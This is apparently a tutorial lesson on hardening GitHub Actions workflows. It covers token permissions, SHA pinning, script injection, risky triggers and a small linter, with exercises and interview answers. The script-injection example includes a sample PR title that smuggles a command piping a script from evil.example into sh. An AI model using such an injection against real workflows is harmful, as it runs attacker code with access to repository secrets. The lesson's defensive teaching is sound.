---
title: Actions security hardening
description: Least-privilege GITHUB_TOKEN, pinning third-party actions to full commit SHAs, script injection through untrusted contexts, pull_request_target and workflow_run pitfalls, self-hosted runner risks, cache and artifact poisoning, and a from-scratch workflow linter.
minutes: 18
objectives:
  - Harden a workflow against supply-chain and injection attacks
  - Explain why tags are mutable and SHAs are not
  - Lint a workflow for the most common mistakes
---

## Explain it like I'm 10

Workflows run with access to your code and tokens, so a careless workflow can let attackers in. Hardening means giving the robot the least power it needs and never trusting text that outsiders control.

Think of a school robot that reads notes from anyone and follows them. If a stranger writes "open the office door" on a note and the robot treats notes as orders, trouble follows. Hardening teaches the robot: treat outsiders' notes as plain words, carry only the keys you need, and only use tools from trusted makers checked by exact serial number.

Tiny example: a step runs "echo ${{ github.event.issue.title }}". A user titles an issue with a command inside, and it runs. Fix: pass the title through an environment variable and quote it. Also pin "actions/checkout" to a full commit id, not "@v4", and set "permissions: contents: read".

Words to know:
- **Least privilege**: give only the permissions truly needed.
- **Pinning to a SHA**: referencing an action by an exact commit id.
- **Script injection**: untrusted text ending up executed as code.
- **pull_request_target / workflow_run**: triggers that run with more power, risky with fork code.
- **Self-hosted runner**: your own machine running jobs, risky with untrusted code.
- **Cache poisoning**: an attacker planting bad files in a shared cache.
- **Linter**: a tool that checks files for risky patterns.

## The checklist

1. **Least privilege**: set `permissions:` at workflow level to `contents: read` (or `{}`), and grant more per job.
   Set the org/repo default token permission to read-only.
2. **Pin actions to a full-length commit SHA**: `uses: actions/checkout@<40-hex sha> # v4.2.2`. Tags and branches
   are mutable; a compromised maintainer account (or a moved tag, as in the 2025 `tj-actions/changed-files`
   incident) silently changes what runs. Dependabot (`github-actions` ecosystem) updates SHA pins, and org policy can
   **require SHA pinning** and restrict allowed actions.
3. **No script injection**: never interpolate untrusted context values (`github.event.pull_request.title`,
   `.body`, `github.head_ref`, issue comments, commit messages) directly into `run:`. Pass them through `env:`.
4. **`pull_request_target` and `workflow_run`** run with secrets and a write token: never check out and execute
   the PR's code there.
5. **Self-hosted runners** on public repos let anyone's PR run code on your machine; use ephemeral, isolated runners
   (or only GitHub-hosted) and runner groups.
6. **Secrets**: OIDC instead of long-lived keys, environment secrets behind approvals, mask derived values.
7. **Untrusted artifacts and caches**: treat downloaded artifacts from PR runs as data, never execute them in a
   privileged workflow.
8. **CODEOWNERS on `.github/workflows/`** so workflow changes need security review; `persist-credentials: false`
   on checkout when later steps do not need to push.

## Script injection, concretely

```yaml
# VULNERABLE: the title is pasted into the script before bash runs
- run: echo "Checking PR: ${{ github.event.pull_request.title }}"
# A title like:  a"; curl -sSf https://evil.example/x | sh; echo "
# becomes shell code with access to the job's token and secrets.

# SAFE: the value is an environment variable, never parsed as code
- env:
    TITLE: ${{ github.event.pull_request.title }}
  run: echo "Checking PR: $TITLE"
```

```python run
title = 'fix"; echo PWNED; echo "'
template_vulnerable = 'echo "Checking PR: ${{ github.event.pull_request.title }}"'
rendered = template_vulnerable.replace("${{ github.event.pull_request.title }}", title)
print("script bash would run:", rendered)
commands = [c.strip() for c in rendered.split(";")]
print("commands:", commands)
print("injected:", any(c == "echo PWNED" for c in commands))
```

## A tiny workflow linter

Real tools: **zizmor**, **actionlint**, OpenSSF Scorecard, CodeQL for Actions. The core checks fit in a few lines:

```python run
import re

UNTRUSTED = re.compile(r"\$\{\{\s*github\.(event\.(pull_request\.(title|body|head\.ref)|issue\.(title|body)|comment\.body"
                       r"|head_commit\.message|commits)|head_ref)[^}]*\}\}")
SHA = re.compile(r"@[0-9a-f]{40}$")

def lint(workflow: str):
    findings = []
    lines = workflow.splitlines()
    if not any(l.startswith("permissions:") for l in lines):
        findings.append("no top-level permissions: GITHUB_TOKEN may have broad defaults")
    if "pull_request_target" in workflow and re.search(r"ref:\s*\$\{\{\s*github\.event\.pull_request\.head", workflow):
        findings.append("pull_request_target checks out PR head: untrusted code with secrets")
    in_run = False
    for n, line in enumerate(lines, 1):
        s = line.strip()
        m = re.match(r"-?\s*uses:\s*([^\s#]+)", s)
        if m and not m.group(1).startswith(("./", "docker://")) and not SHA.search(m.group(1)):
            findings.append(f"line {n}: {m.group(1)} not pinned to a commit SHA")
        if s.startswith(("run:", "- run:")):
            in_run = True
        elif re.match(r"-?\s*[a-z-]+:", s) and not s.startswith(("run:", "- run:")):
            in_run = False
        if in_run and UNTRUSTED.search(line):
            findings.append(f"line {n}: untrusted context in run: (script injection)")
    return findings

wf = """on: pull_request_target
jobs:
  greet:
    runs-on: ubuntu-latest
    steps:
      - uses: actions/checkout@v4
        with:
          ref: ${{ github.event.pull_request.head.sha }}
      - uses: actions/setup-node@1d0ff469b7ec7b3cb9d8673fde0c81c44821de2a
      - run: echo "Thanks for ${{ github.event.pull_request.title }}"
      - uses: ./.github/actions/local
"""
for f in lint(wf):
    print(f)
```

## Exercise

Write `harden(line)` that rewrites a single-line step of the form `- run: <cmd>` containing
`${{ github.event.pull_request.title }}` or `${{ github.head_ref }}` into the safe form: return a list of YAML lines
with an `env:` block (`PR_TITLE` / `HEAD_REF`) and the run command using `"$PR_TITLE"` / `"$HEAD_REF"`. Lines
without untrusted input are returned unchanged (as a one-element list).

```python exercise id=harden
def harden(line):
    # TODO
    return [line]

for l in harden('- run: echo "PR ${{ github.event.pull_request.title }} from ${{ github.head_ref }}"'):
    print(l)
print(harden("- run: npm test"))
```

```text expect id=harden
- env:
    PR_TITLE: ${{ github.event.pull_request.title }}
    HEAD_REF: ${{ github.head_ref }}
  run: echo "PR $PR_TITLE from $HEAD_REF"
['- run: npm test']
```

```python solution id=harden
def harden(line):
    mapping = {"${{ github.event.pull_request.title }}": "PR_TITLE", "${{ github.head_ref }}": "HEAD_REF"}
    used = [(expr, var) for expr, var in mapping.items() if expr in line]
    if not used:
        return [line]
    cmd = line.split("run:", 1)[1].strip()
    for expr, var in used:
        cmd = cmd.replace(expr, "$" + var)
    return ["- env:"] + [f"    {var}: {expr}" for expr, var in used] + [f"  run: {cmd}"]

for l in harden('- run: echo "PR ${{ github.event.pull_request.title }} from ${{ github.head_ref }}"'):
    print(l)
print(harden("- run: npm test"))
```

Note the safe command quotes the variables (`"$PR_TITLE"` inside the existing double quotes), so the shell treats
the value as data, including spaces and metacharacters.

## Interview check

**Q: Why pin actions by SHA rather than `@v4`?**
> A tag can be moved to malicious code by anyone who controls the action's repository; a full commit SHA is immutable. Pin by SHA with a version comment and let Dependabot propose updates, and restrict allowed actions via org policy.

**Q: What is script injection in Actions and how do you prevent it?**
> `${{ }}` expressions are substituted into the script text before the shell runs, so attacker-controlled fields (PR titles, branch names, comments) become code. Pass them via `env:` and reference `$VAR`, or use an action input, and validate them.

**Q: What is a "pwn request"?**
> A `pull_request_target` (or `workflow_run`) workflow that checks out and runs code from a fork PR while having secrets and a write token. Fix: use `pull_request` for building untrusted code; keep `pull_request_target` for metadata-only tasks; split into an unprivileged build and a privileged step that treats outputs as data.

**Q: What should the default `GITHUB_TOKEN` permissions be?**
> Read-only at the org/repo level, `permissions: contents: read` at the top of each workflow, and per-job grants like `pull-requests: write`, `packages: write` or `id-token: write` only where needed.

**Q: Risks of self-hosted runners?**
> Persistent machines can be backdoored by one malicious job and leak to later jobs; on public repos any fork PR can run code on them. Use ephemeral (just-in-time) runners, runner groups restricted to specific repos, no public repo access, network isolation, and least-privileged cloud identity.
